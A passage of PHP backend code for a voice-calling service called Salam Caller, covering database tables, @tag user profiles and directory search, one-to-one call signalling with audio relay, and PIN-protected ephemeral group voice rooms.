            sender_device_id TEXT NOT NULL,
            sender_tag TEXT NOT NULL,
            sender_display TEXT NOT NULL DEFAULT '',
            recipient_tag TEXT NOT NULL COLLATE NOCASE,
            recipient_device_id TEXT NOT NULL DEFAULT '',
            duration_sec INTEGER NOT NULL DEFAULT 0,
            mime_type TEXT NOT NULL DEFAULT 'audio/mp4',
            codec TEXT NOT NULL DEFAULT 'aac',
            size_bytes INTEGER NOT NULL DEFAULT 0,
            audio_b64 TEXT NOT NULL,
            context_note TEXT NOT NULL DEFAULT '',
            is_read INTEGER NOT NULL DEFAULT 0,
            created_at INTEGER NOT NULL
        )
    ");
    $pdo->exec('CREATE INDEX IF NOT EXISTS idx_tvc_callee ON tag_voice_calls(callee_device_id, status, updated_at)');
    $pdo->exec('CREATE INDEX IF NOT EXISTS idx_tca_pull ON tag_call_audio(call_id, seq)');
    $pdo->exec('CREATE INDEX IF NOT EXISTS idx_icm_key ON incall_chat_messages(channel_key, id)');
    $pdo->exec('CREATE INDEX IF NOT EXISTS idx_trm_code ON tag_room_messages(room_code, id)');
    $pdo->exec('CREATE INDEX IF NOT EXISTS idx_tra_code ON tag_room_audio(room_code, seq)');
    $pdo->exec('CREATE INDEX IF NOT EXISTS idx_tvn_rcpt ON tag_voice_notes(recipient_tag, created_at)');

    $salamDomain = 'salam864.shop';
    $cleanTag = static function (string $raw): string {
        $t = strtolower(trim($raw));
        $t = ltrim($t, '@');
        if (strpos($t, '@') !== false) {
            $t = explode('@', $t, 2)[0];
        }
        $t = (string)preg_replace('/[^a-z0-9_]/', '', $t);
        return substr($t, 0, 24);
    };
    $isValidTag = static function (string $t): bool {
        return (bool)preg_match('/^[a-z][a-z0-9_]{2,23}$/', $t);
    };
    $getMyProfile = static function (PDO $pdo, string $devId): ?array {
        $st = $pdo->prepare('SELECT * FROM tag_profiles WHERE device_id = ? LIMIT 1');
        $st->execute([$devId]);
        $r = $st->fetch();
        return is_array($r) ? $r : null;
    };
    $isBlockedBetween = static function (PDO $pdo, string $receiverDevId, string $senderDevId, string $senderTag): bool {
        $st = $pdo->prepare('SELECT 1 FROM tag_blocks WHERE blocker_device_id = ? AND (blocked_device_id = ? OR lower(blocked_tag) = lower(?)) LIMIT 1');
        $st->execute([$receiverDevId, $senderDevId, $senderTag]);
        return (bool)$st->fetchColumn();
    };
    $wipeRoomCompletely = static function (PDO $pdo, string $code): void {
        $pdo->prepare('DELETE FROM tag_room_audio WHERE room_code = ?')->execute([$code]);
        $pdo->prepare('DELETE FROM tag_room_messages WHERE room_code = ?')->execute([$code]);
        $pdo->prepare('DELETE FROM tag_room_members WHERE room_code = ?')->execute([$code]);
        $pdo->prepare('DELETE FROM tag_rooms WHERE room_code = ?')->execute([$code]);
    };

    // Lightweight periodic ephemeral cleanup
    if (($now % 4) === 0 || in_array($action, ['tag_call_invite', 'room_create', 'room_leave'], true)) {
        $pdo->prepare("UPDATE tag_voice_calls SET status = 'missed', updated_at = ? WHERE status = 'ringing' AND created_at < ?")
            ->execute([$now, $now - 55]);
        $pdo->prepare("UPDATE tag_voice_calls SET status = 'ended', updated_at = ? WHERE status = 'accepted' AND updated_at < ?")
            ->execute([$now, $now - 90]);
        $pdo->prepare('DELETE FROM tag_call_audio WHERE created_at < ?')->execute([$now - 12]);
        $pdo->prepare('DELETE FROM tag_voice_calls WHERE updated_at < ?')->execute([$now - 900]);
        $pdo->prepare('DELETE FROM incall_chat_messages WHERE created_at < ?')->execute([$now - 7200]);
        $pdo->prepare('DELETE FROM tag_room_audio WHERE created_at < ?')->execute([$now - 12]);
        $pdo->prepare('DELETE FROM tag_room_members WHERE last_seen_at < ?')->execute([$now - 35]);

        // Auto-burn any empty burnable rooms older than 20s
        $emptyBurn = $pdo->prepare("
            SELECT r.room_code FROM tag_rooms r
            WHERE r.is_burnable = 1 AND r.created_at < ?
              AND NOT EXISTS (SELECT 1 FROM tag_room_members m WHERE m.room_code = r.room_code)
            LIMIT 25
        ");
        $emptyBurn->execute([$now - 20]);
        foreach ($emptyBurn->fetchAll() as $er) {
            $wipeRoomCompletely($pdo, (string)$er['room_code']);
        }
        // Expire idle standard rooms after 2 hours
        $staleRooms = $pdo->prepare('SELECT room_code FROM tag_rooms WHERE updated_at < ? LIMIT 25');
        $staleRooms->execute([$now - 7200]);
        foreach ($staleRooms->fetchAll() as $sr) {
            $wipeRoomCompletely($pdo, (string)$sr['room_code']);
        }
        // Expire old voice notes after 7 days
        $pdo->prepare('DELETE FROM tag_voice_notes WHERE created_at < ?')->execute([$now - 604800]);
    }

    // 1) @TAG PROFILE & DIRECTORY
    if ($action === 'tag_profile_get') {
        $prof = $getMyProfile($pdo, $deviceId);
        json_response([
            'ok' => true,
            'has_profile' => $prof !== null,
            'profile' => $prof ? [
                'tag_handle' => (string)$prof['tag_handle'],
                'display_name' => (string)$prof['display_name'],
                'bio' => (string)$prof['bio'],
                'hide_from_directory' => (int)$prof['hide_from_directory'] === 1,
                'low_data_pref' => (int)$prof['low_data_pref'] === 1,
                'domain' => $salamDomain,
                'full_tag' => '@' . (string)$prof['tag_handle'] . '@' . $salamDomain,
                'invite_uri' => 'https://' . $salamDomain . '/tag/' . (string)$prof['tag_handle'],
            ] : null,
        ]);
    }

    if ($action === 'tag_profile_set') {
        $handle = $cleanTag((string)($input['tag_handle'] ?? ''));
        $disp = substr(trim((string)($input['display_name'] ?? '')), 0, 50);
        $bio = substr(trim((string)($input['bio'] ?? '')), 0, 120);
        $hideDir = !empty($input['hide_from_directory']) ? 1 : 0;
        $lowDataPref = !empty($input['low_data_pref']) ? 1 : 0;

        if (!$isValidTag($handle)) {
            json_response(['ok' => false, 'error' => 'Tag must be 3-24 characters, start with a letter, and use only a-z, 0-9, or _'], 400);
        }
        $reserved = ['admin', 'support', 'system', 'root', 'moderator', 'official', 'staff'];
        if (in_array($handle, $reserved, true)) {
            json_response(['ok' => false, 'error' => 'This @tag is reserved. Please pick another username.'], 409);
        }

        $chk = $pdo->prepare('SELECT device_id FROM tag_profiles WHERE lower(tag_handle) = lower(?) AND device_id <> ? LIMIT 1');
        $chk->execute([$handle, $deviceId]);
        if ($chk->fetch()) {
            json_response(['ok' => false, 'code' => 'tag_taken', 'error' => '@' . $handle . ' is already taken. Try another tag.'], 409);
        }

        $existing = $getMyProfile($pdo, $deviceId);
        $finalDisp = $disp !== '' ? $disp : ('@' . $handle);
        if ($existing) {
            $pdo->prepare('UPDATE tag_profiles SET tag_handle = ?, display_name = ?, bio = ?, hide_from_directory = ?, low_data_pref = ?, updated_at = ? WHERE device_id = ?')
                ->execute([$handle, $finalDisp, $bio, $hideDir, $lowDataPref, $now, $deviceId]);
        } else {
            $pdo->prepare('INSERT INTO tag_profiles (device_id, tag_handle, display_name, bio, hide_from_directory, low_data_pref, created_at, updated_at) VALUES (?, ?, ?, ?, ?, ?, ?, ?)')
                ->execute([$deviceId, $handle, $finalDisp, $bio, $hideDir, $lowDataPref, $now, $now]);
        }

        json_response([
            'ok' => true,
            'profile' => [
                'tag_handle' => $handle,
                'display_name' => $finalDisp,
                'bio' => $bio,
                'hide_from_directory' => $hideDir === 1,
                'low_data_pref' => $lowDataPref === 1,
                'domain' => $salamDomain,
                'full_tag' => '@' . $handle . '@' . $salamDomain,
                'invite_uri' => 'https://' . $salamDomain . '/tag/' . $handle,
            ],
        ]);
    }

    if ($action === 'tag_directory_search') {
        $rawQ = trim((string)($input['query'] ?? ''));
        $q = $cleanTag($rawQ);
        $onlineCutoff = $now - ONLINE_TIMEOUT_SECONDS;
        $exactMatch = null;
        if ($q !== '' && $isValidTag($q)) {
            $ex = $pdo->prepare('
                SELECT p.tag_handle, p.display_name, p.bio, p.device_id, COALESCE(d.last_seen_at, p.updated_at) AS seen_at
                FROM tag_profiles p
                LEFT JOIN devices d ON d.device_id = p.device_id
                WHERE lower(p.tag_handle) = lower(?) AND p.device_id <> ? AND COALESCE(d.is_blocked, 0) = 0
                LIMIT 1
            ');
            $ex->execute([$q, $deviceId]);
            $er = $ex->fetch();
            if ($er) {
                $exactMatch = [
                    'tag_handle' => (string)$er['tag_handle'],
                    'display_name' => (string)$er['display_name'],
                    'bio' => (string)$er['bio'],
                    'online' => (int)$er['seen_at'] >= $onlineCutoff,
                    'last_seen_at' => (int)$er['seen_at'],
                ];
            }
        }

        $like = '%' . strtolower(ltrim($rawQ, '@')) . '%';
        if ($rawQ === '') {
            $st = $pdo->prepare('
                SELECT p.tag_handle, p.display_name, p.bio, COALESCE(d.last_seen_at, p.updated_at) AS seen_at
                FROM tag_profiles p
                LEFT JOIN devices d ON d.device_id = p.device_id
                WHERE p.hide_from_directory = 0 AND p.device_id <> ? AND COALESCE(d.is_blocked, 0) = 0
                  AND NOT EXISTS (SELECT 1 FROM tag_blocks b WHERE b.blocker_device_id = ? AND lower(b.blocked_tag) = lower(p.tag_handle))
                ORDER BY seen_at DESC
                LIMIT 30
            ');
            $st->execute([$deviceId, $deviceId]);
        } else {
            $st = $pdo->prepare('
                SELECT p.tag_handle, p.display_name, p.bio, COALESCE(d.last_seen_at, p.updated_at) AS seen_at
                FROM tag_profiles p
                LEFT JOIN devices d ON d.device_id = p.device_id
                WHERE p.hide_from_directory = 0 AND p.device_id <> ? AND COALESCE(d.is_blocked, 0) = 0
                  AND (lower(p.tag_handle) LIKE ? OR lower(p.display_name) LIKE ?)
                  AND NOT EXISTS (SELECT 1 FROM tag_blocks b WHERE b.blocker_device_id = ? AND lower(b.blocked_tag) = lower(p.tag_handle))
                ORDER BY seen_at DESC
                LIMIT 30
            ');
            $st->execute([$deviceId, $like, $like, $deviceId]);
        }

        $items = [];
        $seenTags = [];
        if ($exactMatch !== null) {
            $items[] = $exactMatch;
            $seenTags[strtolower($exactMatch['tag_handle'])] = true;
        }
        foreach ($st->fetchAll() as $r) {
            $th = strtolower((string)$r['tag_handle']);
            if (isset($seenTags[$th])) continue;
            $seenTags[$th] = true;
            $items[] = [
                'tag_handle' => (string)$r['tag_handle'],
                'display_name' => (string)$r['display_name'],
                'bio' => (string)$r['bio'],
                'online' => (int)$r['seen_at'] >= $onlineCutoff,
                'last_seen_at' => (int)$r['seen_at'],
            ];
        }
        json_response(['ok' => true, 'users' => $items]);
    }

    if ($action === 'tag_resolve') {
        $handle = $cleanTag((string)($input['tag_handle'] ?? ''));
        if (!$isValidTag($handle)) {
            json_response(['ok' => false, 'error' => 'Invalid @tag format'], 400);
        }
        $st = $pdo->prepare('
            SELECT p.tag_handle, p.display_name, p.bio, COALESCE(d.last_seen_at, p.updated_at) AS seen_at
            FROM tag_profiles p
            LEFT JOIN devices d ON d.device_id = p.device_id
            WHERE lower(p.tag_handle) = lower(?) AND COALESCE(d.is_blocked, 0) = 0
            LIMIT 1
        ');
        $st->execute([$handle]);
        $r = $st->fetch();
        if (!$r) {
            json_response(['ok' => false, 'code' => 'not_found', 'error' => '@' . $handle . ' not found on Salam Caller'], 200);
        }
        $onlineCutoff = $now - ONLINE_TIMEOUT_SECONDS;
        json_response([
            'ok' => true,
            'user' => [
                'tag_handle' => (string)$r['tag_handle'],
                'display_name' => (string)$r['display_name'],
                'bio' => (string)$r['bio'],
                'online' => (int)$r['seen_at'] >= $onlineCutoff,
            ],
        ]);
    }

    // 2) NUMBERLESS @TAG VOICE CALLING + AUDIO RELAY
    if ($action === 'tag_call_invite') {
        $me = $getMyProfile($pdo, $deviceId);
        if (!$me) {
            json_response(['ok' => false, 'code' => 'no_tag', 'error' => 'Claim your @tag username first before making a tag call.'], 200);
        }
        $targetTag = $cleanTag((string)($input['target_tag'] ?? ''));
        $lowData = !empty($input['low_data']) ? 1 : 0;
        if (!$isValidTag($targetTag)) {
            json_response(['ok' => false, 'error' => 'Enter a valid @tag username (e.g. @friend)'], 400);
        }
        if (strtolower($targetTag) === strtolower((string)$me['tag_handle'])) {
            json_response(['ok' => false, 'error' => 'You cannot call your own @tag.'], 400);
        }

        $tStmt = $pdo->prepare('
            SELECT p.device_id, p.tag_handle, p.display_name, COALESCE(d.last_seen_at, p.updated_at) AS seen_at
            FROM tag_profiles p
            LEFT JOIN devices d ON d.device_id = p.device_id
            WHERE lower(p.tag_handle) = lower(?) AND COALESCE(d.is_blocked, 0) = 0
            LIMIT 1
        ');
        $tStmt->execute([$targetTag]);
        $target = $tStmt->fetch();
        if (!$target) {
            json_response(['ok' => false, 'code' => 'not_found', 'error' => '@' . $targetTag . ' is not registered on Salam Caller.'], 200);
        }

        $calleeDev = (string)$target['device_id'];
        if ($isBlockedBetween($pdo, $calleeDev, $deviceId, (string)$me['tag_handle'])) {
            json_response(['ok' => false, 'code' => 'blocked', 'error' => 'Unable to ring @' . $targetTag . ' right now.'], 200);
        }

        // Rate limit: max 25 tag calls per 10 minutes per device
        $rl = $pdo->prepare('SELECT COUNT(*) FROM tag_voice_calls WHERE caller_device_id = ? AND created_at >= ?');
        $rl->execute([$deviceId, $now - 600]);
        if ((int)$rl->fetchColumn() >= 25) {
            json_response(['ok' => false, 'error' => 'Too many calls in a short time. Please wait a moment.'], 429);
        }

        $pdo->prepare("UPDATE tag_voice_calls SET status = 'ended', updated_at = ? WHERE caller_device_id = ? AND status IN ('ringing','accepted')")
            ->execute([$now, $deviceId]);

        $callId = bin2hex(random_bytes(12));
        $pdo->prepare('
            INSERT INTO tag_voice_calls (call_id, caller_device_id, caller_tag, caller_display, callee_device_id, callee_tag, low_data, status, created_at, updated_at)
            VALUES (?, ?, ?, ?, ?, ?, ?, ?, ?, ?)
        ')->execute([
            $callId, $deviceId, (string)$me['tag_handle'], (string)$me['display_name'],
            $calleeDev, (string)$target['tag_handle'], $lowData, 'ringing', $now, $now,
        ]);

        json_response([
            'ok' => true,
            'call_id' => $callId,
            'callee_tag' => (string)$target['tag_handle'],
            'callee_display' => (string)$target['display_name'],
            'callee_online' => (int)$target['seen_at'] >= ($now - ONLINE_TIMEOUT_SECONDS),
            'status' => 'ringing',
        ]);
    }

    if ($action === 'tag_call_poll') {
        $incoming = null;
        $inStmt = $pdo->prepare("
            SELECT call_id, caller_tag, caller_display, low_data, created_at
            FROM tag_voice_calls
            WHERE callee_device_id = ? AND status = 'ringing' AND created_at >= ?
            ORDER BY created_at DESC LIMIT 1
        ");
        $inStmt->execute([$deviceId, $now - 50]);
        $ir = $inStmt->fetch();
        if ($ir) {
            $incoming = [
                'call_id' => (string)$ir['call_id'],
                'caller_tag' => (string)$ir['caller_tag'],
                'caller_display' => (string)$ir['caller_display'],
                'low_data' => (int)$ir['low_data'] === 1,
                'created_at' => (int)$ir['created_at'],
            ];
        }

        $active = null;
        $cid = preg_replace('/[^a-f0-9]/i', '', (string)($input['call_id'] ?? ''));
        if ($cid !== '' && strlen($cid) <= 40) {
            $cs = $pdo->prepare('SELECT call_id, caller_device_id, callee_device_id, caller_tag, callee_tag, low_data, status, updated_at FROM tag_voice_calls WHERE call_id = ? LIMIT 1');
            $cs->execute([$cid]);
            $cr = $cs->fetch();
            if ($cr && ((string)$cr['caller_device_id'] === $deviceId || (string)$cr['callee_device_id'] === $deviceId)) {
                $active = [
                    'call_id' => (string)$cr['call_id'],
                    'status' => (string)$cr['status'],
                    'low_data' => (int)$cr['low_data'] === 1,
                    'updated_at' => (int)$cr['updated_at'],
                ];
            }
        }

        // Also return unread voice note count
        $unreadNotes = 0;
        $me = $getMyProfile($pdo, $deviceId);
        if ($me) {
            $un = $pdo->prepare('SELECT COUNT(*) FROM tag_voice_notes WHERE (recipient_device_id = ? OR lower(recipient_tag) = lower(?)) AND is_read = 0');
            $un->execute([$deviceId, (string)$me['tag_handle']]);
            $unreadNotes = (int)$un->fetchColumn();
        }

        json_response([
            'ok' => true,
            'incoming_call' => $incoming,
            'call' => $active,
            'unread_voice_notes' => $unreadNotes,
        ]);
    }

    if ($action === 'tag_call_respond') {
        $cid = preg_replace('/[^a-f0-9]/i', '', (string)($input['call_id'] ?? ''));
        $decision = strtolower(trim((string)($input['decision'] ?? '')));
        if ($cid === '' || !in_array($decision, ['accept', 'reject', 'end', 'busy'], true)) {
            json_response(['ok' => false, 'error' => 'Invalid call response'], 400);
        }
        $cs = $pdo->prepare('SELECT caller_device_id, callee_device_id, status FROM tag_voice_calls WHERE call_id = ? LIMIT 1');
        $cs->execute([$cid]);
        $cr = $cs->fetch();
        if (!$cr) {
            json_response(['ok' => true, 'status' => 'ended']);
        }
        if ((string)$cr['caller_device_id'] !== $deviceId && (string)$cr['callee_device_id'] !== $deviceId) {
            json_response(['ok' => false, 'error' => 'Forbidden'], 403);
        }
        $newStatus = $decision === 'accept' ? 'accepted' : ($decision === 'reject' ? 'rejected' : ($decision === 'busy' ? 'busy' : 'ended'));
        $pdo->prepare('UPDATE tag_voice_calls SET status = ?, updated_at = ? WHERE call_id = ?')->execute([$newStatus, $now, $cid]);
        if ($newStatus !== 'accepted') {
            $pdo->prepare('DELETE FROM tag_call_audio WHERE call_id = ?')->execute([$cid]);
        }
        json_response(['ok' => true, 'call_id' => $cid, 'status' => $newStatus]);
    }

    if ($action === 'tag_audio_push') {
        $cid = preg_replace('/[^a-f0-9]/i', '', (string)($input['call_id'] ?? ''));
        $seq = max(1, (int)($input['seq'] ?? 1));
        $sr = in_array((int)($input['sample_rate'] ?? 8000), [4000, 8000, 16000], true) ? (int)$input['sample_rate'] : 8000;
        $codec = in_array((string)($input['codec'] ?? 'pcmu'), ['pcmu', 'pcmu_ld'], true) ? (string)$input['codec'] : 'pcmu';
        $b64 = trim((string)($input['audio_b64'] ?? ''));
        if ($cid === '' || $b64 === '' || strlen($b64) > 32000 || !preg_match('/^[A-Za-z0-9+\/=]+$/', $b64)) {
            json_response(['ok' => false, 'error' => 'Invalid audio frame'], 400);
        }
        $cs = $pdo->prepare('SELECT caller_device_id, callee_device_id, status FROM tag_voice_calls WHERE call_id = ? LIMIT 1');
        $cs->execute([$cid]);
        $cr = $cs->fetch();
        if (!$cr) json_response(['ok' => false, 'status' => 'ended']);
        if ((string)$cr['caller_device_id'] !== $deviceId && (string)$cr['callee_device_id'] !== $deviceId) {
            json_response(['ok' => false, 'error' => 'Forbidden'], 403);
        }
        if ((string)$cr['status'] !== 'accepted') {
            json_response(['ok' => false, 'status' => (string)$cr['status']]);
        }
        $pdo->prepare('INSERT OR REPLACE INTO tag_call_audio (call_id, sender_device_id, seq, sample_rate, codec, audio_b64, created_at) VALUES (?, ?, ?, ?, ?, ?, ?)')
            ->execute([$cid, $deviceId, $seq, $sr, $codec, $b64, $now]);
        $pdo->prepare('DELETE FROM tag_call_audio WHERE call_id = ? AND sender_device_id = ? AND seq < ?')
            ->execute([$cid, $deviceId, $seq - 16]);
        $pdo->prepare('UPDATE tag_voice_calls SET updated_at = ? WHERE call_id = ?')->execute([$now, $cid]);
        json_response(['ok' => true, 'seq' => $seq, 'status' => 'accepted']);
    }

    if ($action === 'tag_audio_pull') {
        $cid = preg_replace('/[^a-f0-9]/i', '', (string)($input['call_id'] ?? ''));
        $sinceSeq = max(0, (int)($input['since_seq'] ?? 0));
        if ($cid === '') json_response(['ok' => false, 'error' => 'call_id required'], 400);
        $cs = $pdo->prepare('SELECT caller_device_id, callee_device_id, status FROM tag_voice_calls WHERE call_id = ? LIMIT 1');
        $cs->execute([$cid]);
        $cr = $cs->fetch();
        if (!$cr) json_response(['ok' => true, 'status' => 'ended', 'chunks' => []]);
        if ((string)$cr['caller_device_id'] !== $deviceId && (string)$cr['callee_device_id'] !== $deviceId) {
            json_response(['ok' => false, 'error' => 'Forbidden'], 403);
        }
        $st = $pdo->prepare('SELECT seq, sample_rate, codec, audio_b64 FROM tag_call_audio WHERE call_id = ? AND sender_device_id <> ? AND seq > ? ORDER BY seq ASC LIMIT 8');
        $st->execute([$cid, $deviceId, $sinceSeq]);
        $chunks = [];
        foreach ($st->fetchAll() as $r) {
            $chunks[] = [
                'seq' => (int)$r['seq'],
                'sample_rate' => (int)$r['sample_rate'],
                'codec' => (string)$r['codec'],
                'audio_b64' => (string)$r['audio_b64'],
            ];
        }
        json_response(['ok' => true, 'status' => (string)$cr['status'], 'chunks' => $chunks]);
    }

    // 3) GROUP VOICE CALL ROOMS & BURNABLE PIN-LOCKED SECRET ROOMS
    if ($action === 'room_create') {
        $me = $getMyProfile($pdo, $deviceId);
        $myTag = $me ? (string)$me['tag_handle'] : ('user_' . substr(md5($deviceId), 0, 5));
        $myDisp = $me ? (string)$me['display_name'] : $myTag;
        $title = substr(trim((string)($input['title'] ?? 'Private Voice Room')), 0, 48);
        if ($title === '') $title = 'Private Voice Room';
        $isBurnable = !empty($input['is_burnable']) ? 1 : 0;
        $pin = trim((string)($input['pin'] ?? ''));
        if ($pin !== '' && !preg_match('/^[0-9]{4,8}$/', $pin)) {
            json_response(['ok' => false, 'error' => 'Room PIN must be 4 to 8 digits'], 400);
        }
        if ($isBurnable === 1 && $pin === '') {
            json_response(['ok' => false, 'error' => 'Burnable Secret Room requires a 4-8 digit PIN'], 400);
        }
        $rl = $pdo->prepare('SELECT COUNT(*) FROM tag_rooms WHERE host_device_id = ? AND created_at >= ?');
        $rl->execute([$deviceId, $now - 600]);
        if ((int)$rl->fetchColumn() >= 15) {
            json_response(['ok' => false, 'error' => 'Room creation rate limit reached. Try again shortly.'], 429);
        }

        $alphabet = 'ABCDEFGHJKLMNPQRSTUVWXYZ23456789';
        $code = '';
        for ($i = 0; $i < 6; $i++) {
            $code .= $alphabet[random_int(0, strlen($alphabet) - 1)];
        }
        $pinHash = $pin !== '' ? password_hash($pin, PASSWORD_DEFAULT) : '';
        $pdo->prepare('INSERT INTO tag_rooms (room_code, title, host_device_id, host_tag, is_burnable, pin_hash, max_members, status, created_at, updated_at) VALUES (?, ?, ?, ?, ?, ?, 8, ?, ?, ?)')
            ->execute([$code, $title, $deviceId, $myTag, $isBurnable, $pinHash, 'active', $now, $now]);
        $pdo->prepare('INSERT OR REPLACE INTO tag_room_members (room_code, device_id, tag_handle, display_name, is_muted, is_speaking, last_seen_at) VALUES (?, ?, ?, ?, 0, 0, ?)')
            ->execute([$code, $deviceId, $myTag, $myDisp, $now]);

        json_response([
            'ok' => true,
            'room' => [
                'room_code' => $code,
                'title' => $title,
                'host_tag' => $myTag,
                'is_host' => true,
                'is_burnable' => $isBurnable === 1,
                'has_pin' => $pinHash !== '',
                'invite_uri' => 'https://' . $salamDomain . '/room/' . $code,
            ],
        ]);
    }

    if ($action === 'room_join') {
        $code = strtoupper((string)preg_replace('/[^A-Z0-9]/i', '', (string)($input['room_code'] ?? '')));
        $pin = trim((string)($input['pin'] ?? ''));
        if (strlen($code) < 5 || strlen($code) > 12) {
            json_response(['ok' => false, 'error' => 'Invalid room code'], 400);
        }
        $rs = $pdo->prepare('SELECT * FROM tag_rooms WHERE room_code = ? LIMIT 1');
        $rs->execute([$code]);
        $room = $rs->fetch();
        if (!$room || (string)$room['status'] !== 'active') {
            json_response(['ok' => false, 'code' => 'not_found', 'error' => 'Room not found or already burned & destroyed.'], 200);
        }
        $pinHash = (string)$room['pin_hash'];
        if ($pinHash !== '' && !password_verify($pin, $pinHash)) {
            json_response(['ok' => false, 'code' => 'bad_pin', 'error' => 'Incorrect room PIN.'], 200);
        }
        $cntStmt = $pdo->prepare('SELECT COUNT(*) FROM tag_room_members WHERE room_code = ? AND device_id <> ?');
        $cntStmt->execute([$code, $deviceId]);
        if ((int)$cntStmt->fetchColumn() >= (int)$room['max_members']) {
            json_response(['ok' => false, 'error' => 'Room is full'], 200);
        }
        $me = $getMyProfile($pdo, $deviceId);
        $myTag = $me ? (string)$me['tag_handle'] : ('user_' . substr(md5($deviceId), 0, 5));
        $myDisp = $me ? (string)$me['display_name'] : $myTag;
        $pdo->prepare('INSERT OR REPLACE INTO tag_room_members (room_code, device_id, tag_handle, display_name, is_muted, is_speaking, last_seen_at) VALUES (?, ?, ?, ?, 0, 0, ?)')
            ->execute([$code, $deviceId, $myTag, $myDisp, $now]);
        $pdo->prepare('UPDATE tag_rooms SET updated_at = ? WHERE room_code = ?')->execute([$now, $code]);

        json_response([
            'ok' => true,
            'room' => [
                'room_code' => $code,
                'title' => (string)$room['title'],
                'host_tag' => (string)$room['host_tag'],
                'is_host' => (string)$room['host_device_id'] === $deviceId,
                'is_burnable' => (int)$room['is_burnable'] === 1,
                'has_pin' => $pinHash !== '',
                'invite_uri' => 'https://' . $salamDomain . '/room/' . $code,
            ],
        ]);
    }

    if ($action === 'room_poll') {
        $code = strtoupper((string)preg_replace('/[^A-Z0-9]/i', '', (string)($input['room_code'] ?? '')));
        $sinceMsgId = max(0, (int)($input['since_msg_id'] ?? 0));
        $isMuted = !empty($input['is_muted']) ? 1 : 0;
        $isSpeaking = !empty($input['is_speaking']) ? 1 : 0;
        $rs = $pdo->prepare('SELECT * FROM tag_rooms WHERE room_code = ? LIMIT 1');
        $rs->execute([$code]);
        $room = $rs->fetch();
        if (!$room || (string)$room['status'] !== 'active') {
            json_response(['ok' => true, 'burned' => true, 'members' => [], 'messages' => []]);
        }
        $memChk = $pdo->prepare('SELECT 1 FROM tag_room_members WHERE room_code = ? AND device_id = ? LIMIT 1');
        $memChk->execute([$code, $deviceId]);
        if (!$memChk->fetchColumn()) {
            json_response(['ok' => false, 'code' => 'not_member', 'error' => 'Not joined to this room'], 403);
        }
        $pdo->prepare('UPDATE tag_room_members SET is_muted = ?, is_speaking = ?, last_seen_at = ? WHERE room_code = ? AND device_id = ?')
            ->execute([$isMuted, $isSpeaking, $now, $code, $deviceId]);
        $pdo->prepare('UPDATE tag_rooms SET updated_at = ? WHERE room_code = ?')->execute([$now, $code]);

        $ms = $pdo->prepare('SELECT device_id, tag_handle, display_name, is_muted, is_speaking FROM tag_room_members WHERE room_code = ? AND last_seen_at >= ? ORDER BY tag_handle ASC');
        $ms->execute([$code, $now - 35]);
        $members = [];
        foreach ($ms->fetchAll() as $m) {
            $members[] = [
                'tag_handle' => (string)$m['tag_handle'],
                'display_name' => (string)$m['display_name'],
                'is_muted' => (int)$m['is_muted'] === 1,
                'is_speaking' => (int)$m['is_speaking'] === 1,
                'is_me' => (string)$m['device_id'] === $deviceId,
                'is_host' => (string)$m['device_id'] === (string)$room['host_device_id'],
            ];
        }

        $cs = $pdo->prepare('SELECT id, sender_device_id, sender_label, body, created_at FROM tag_room_messages WHERE room_code = ? AND id > ? ORDER BY id ASC LIMIT 50');
        $cs->execute([$code, $sinceMsgId]);
        $msgs = [];
        foreach ($cs->fetchAll() as $cm) {
            $msgs[] = [
                'id' => (int)$cm['id'],
                'sender_label' => (string)$cm['sender_label'],
                'is_me' => (string)$cm['sender_device_id'] === $deviceId,
                'body' => (string)$cm['body'],
                'created_at' => (int)$cm['created_at'],
            ];
        }

        json_response([
            'ok' => true,
            'burned' => false,
            'title' => (string)$room['title'],
            'is_burnable' => (int)$room['is_burnable'] === 1,
            'is_host' => (string)$room['host_device_id'] === $deviceId,
            'members' => $members,
            'messages' => $msgs,
        ]);
    }

    if ($action === 'room_chat_send') {
        $code = strtoupper((string)preg_replace('/[^A-Z0-9]/i', '', (string)($input['room_code'] ?? '')));
        $body = substr(trim((string)($input['body'] ?? '')), 0, 500);
        if ($code === '' || $body === '') json_response(['ok' => false, 'error' => 'Message cannot be empty'], 400);
        $mc = $pdo->prepare('SELECT tag_handle, display_name FROM tag_room_members WHERE room_code = ? AND device_id = ? LIMIT 1');
        $mc->execute([$code, $deviceId]);
        $m = $mc->fetch();
        if (!$m) json_response(['ok' => false, 'error' => 'Room burned or access denied'], 403);
        $label = '@' . (string)$m['tag_handle'];
        $pdo->prepare('INSERT INTO tag_room_messages (room_code, sender_device_id, sender_label, body, created_at) VALUES (?, ?, ?, ?, ?)')
            ->execute([$code, $deviceId, $label, $body, $now]);
        $id = (int)$pdo->lastInsertId();
        json_response(['ok' => true, 'id' => $id, 'sender_label' => $label, 'created_at' => $now]);
    }

    if ($action === 'room_audio_push') {
        $code = strtoupper((string)preg_replace('/[^A-Z0-9]/i', '', (string)($input['room_code'] ?? '')));
        $seq = max(1, (int)($input['seq'] ?? 1));
        $sr = in_array((int)($input['sample_rate'] ?? 8000), [4000, 8000, 16000], true) ? (int)$input['sample_rate'] : 8000;
        $codec = in_array((string)($input['codec'] ?? 'pcmu'), ['pcmu', 'pcmu_ld'], true) ? (string)$input['codec'] : 'pcmu';
        $b64 = trim((string)($input['audio_b64'] ?? ''));
        if ($code === '' || $b64 === '' || strlen($b64) > 32000 || !preg_match('/^[A-Za-z0-9+\/=]+$/', $b64)) {
            json_response(['ok' => false, 'error' => 'Invalid audio frame'], 400);
        }
        $mc = $pdo->prepare('SELECT tag_handle FROM tag_room_members WHERE room_code = ? AND device_id = ? LIMIT 1');
        $mc->execute([$code, $deviceId]);
        $m = $mc->fetch();
        if (!$m) json_response(['ok' => false, 'burned' => true]);
        $pdo->prepare('INSERT OR REPLACE INTO tag_room_audio (room_code, sender_device_id, sender_tag, seq, sample_rate, codec, audio_b64, created_at) VALUES (?, ?, ?, ?, ?, ?, ?, ?)')
            ->execute([$code, $deviceId, (string)$m['tag_handle'], $seq, $sr, $codec, $b64, $now]);
        $pdo->prepare('DELETE FROM tag_room_audio WHERE room_code = ? AND sender_device_id = ? AND seq < ?')
            ->execute([$code, $deviceId, $seq - 10]);
        $pdo->prepare('UPDATE tag_room_members SET last_seen_at = ?, is_speaking = 1 WHERE room_code = ? AND device_id = ?')
            ->execute([$now, $code, $deviceId]);
        json_response(['ok' => true, 'seq' => $seq]);
    }

    if ($action === 'room_audio_pull') {
        $code = strtoupper((string)preg_replace('/[^A-Z0-9]/i', '', (string)($input['room_code'] ?? '')));
        $sinceMap = is_array($input['since_map'] ?? null) ? $input['since_map'] : [];
